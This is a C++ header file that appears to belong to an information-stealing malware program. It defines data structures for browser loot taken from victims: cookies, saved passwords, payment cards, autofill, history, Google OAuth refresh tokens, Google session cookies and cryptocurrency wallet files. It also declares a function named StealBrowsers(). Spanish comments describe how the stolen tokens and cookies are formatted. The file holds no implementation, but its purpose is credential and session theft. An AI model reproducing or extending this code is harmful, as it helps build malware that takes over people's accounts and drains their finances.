#pragma once
#include <string>
#include <vector>

struct BrowserFile {
    std::string name;
    std::string data;
};

struct BrowserData {
    std::string name;
    std::string cookies;    // Netscape, solo este navegador (todas juntas)
    std::string passwords;
    std::string cards;
    std::string autofill;
    std::string history;
    std::string downloads;
    std::string bookmarks;
    std::string google_oauth;  // "[browser:profile] service | account | refresh_token"
    std::string google_accounts;  // emails sitio + slots multi-login "[browser:profile] email [src]"
    std::string google_cookies;   // subset Netscape solo hosts google (sin header)
    std::string google_ckflags;   // "SID=1 HSID=0 SSID=0 SAPISID=1 APISID=0"
    std::vector<BrowserFile> wallets;
    long npw = 0;
    long nck = 0;
    long nskip = 0;
    long ncard = 0;
    long nhist = 0;
    long nauto = 0;
    long ndl = 0;
    long nbm = 0;
    long ngoogle = 0;
    long ngoogle_acc = 0;
    long ngoogle_ck = 0;
};

struct BrowserOut {
    std::string summary;
    std::vector<BrowserData> items;
    long npw = 0;
    long nck = 0;
    long nskip = 0;
    long ncard = 0;
    long nhist = 0;
    long nauto = 0;
    long ndl = 0;
    long nbm = 0;
    long ngoogle = 0;
    long ngoogle_acc = 0;
    long ngoogle_ck = 0;
    int nbrowsers = 0;
};

BrowserOut StealBrowsers();
